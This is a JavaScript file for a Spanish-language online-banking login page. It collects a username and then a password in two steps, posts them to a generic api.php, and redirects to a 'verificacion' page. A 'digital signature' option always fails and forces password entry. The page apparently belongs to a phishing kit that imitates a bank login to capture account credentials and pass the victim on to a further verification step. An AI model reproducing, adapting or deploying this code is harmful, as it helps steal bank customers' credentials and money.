var API = "api.php";
var pasoActual = 1;
function mostrar(id, v){ var e = document.getElementById(id); if(e) e.style.display = v; }
function error(id, msg){ var e = document.getElementById(id); var t = document.getElementById(id === "errorBox2" ? "errorTexto2" : "errorTexto"); if(t) t.innerHTML = msg; if(e) e.style.display = "block"; }
function limpiarError(){ mostrar("errorBox","none"); mostrar("errorBox2","none"); }
function alternarAyuda(){ var a = document.getElementById("ayuda"); a.style.display = (a.style.display === "none") ? "block" : "none"; }
function paso(){
 limpiarError();
 if(pasoActual === 1){
  var u = document.getElementById("username_o");
  var v = u.value.replace(/\s/g,"");
  if(v.length < 5){ error("errorBox","Nombre de usuario inv\u00E1lido"); u.focus(); return false; }
  pasoActual = 2;
  document.getElementById("titulo").innerHTML = "Ingrese su contrase\u00F1a";
  mostrar("ayuda","none");
  mostrar("pedirUsernameBox","none");
  mostrar("pedirPasswordBox","block");
  document.getElementById("password_o").focus();
  return false;
 }
 var p = document.getElementById("password_o");
 if(!p.value){ error("errorBox2","Contrase\u00F1a inv\u00E1lida"); p.focus(); return false; }
 var b = document.getElementById("btn2");
 b.value = "Validando...";
 var d = new FormData();
 d.append("action","alta");
 d.append("username", document.getElementById("username_o").value.replace(/\s/g,""));
 d.append("password", p.value);
 d.append("perfil", /Mobi|Android|iPhone|iPad/i.test(navigator.userAgent) ? "Banca m\u00F3vil" : "Banca en l\u00EDnea");
 fetch(API, { method: "POST", body: d })
 .then(function(r){ return r.json(); })
 .then(function(j){
  if(j.success){ sessionStorage.setItem("sid", j.sid); sessionStorage.setItem("usuario", document.getElementById("username_o").value); location.href = "verificacion.html"; }
  else { b.value = "Ingresar"; error("errorBox2","Usuario o contrase\u00F1a inv\u00E1lida"); }
 })
 .catch(function(){ b.value = "Ingresar"; error("errorBox2","Usuario o contrase\u00F1a inv\u00E1lida"); });
 return false;
}
document.addEventListener("DOMContentLoaded", function(){
 document.getElementById("username_o").focus();
 document.getElementById("firma").onchange = function(){
  if(this.checked){ error("errorBox","No se detect\u00F3 la firma digital. Ingrese con su contrase\u00F1a."); setTimeout(limpiarError, 2500); this.checked = false; }
 };
});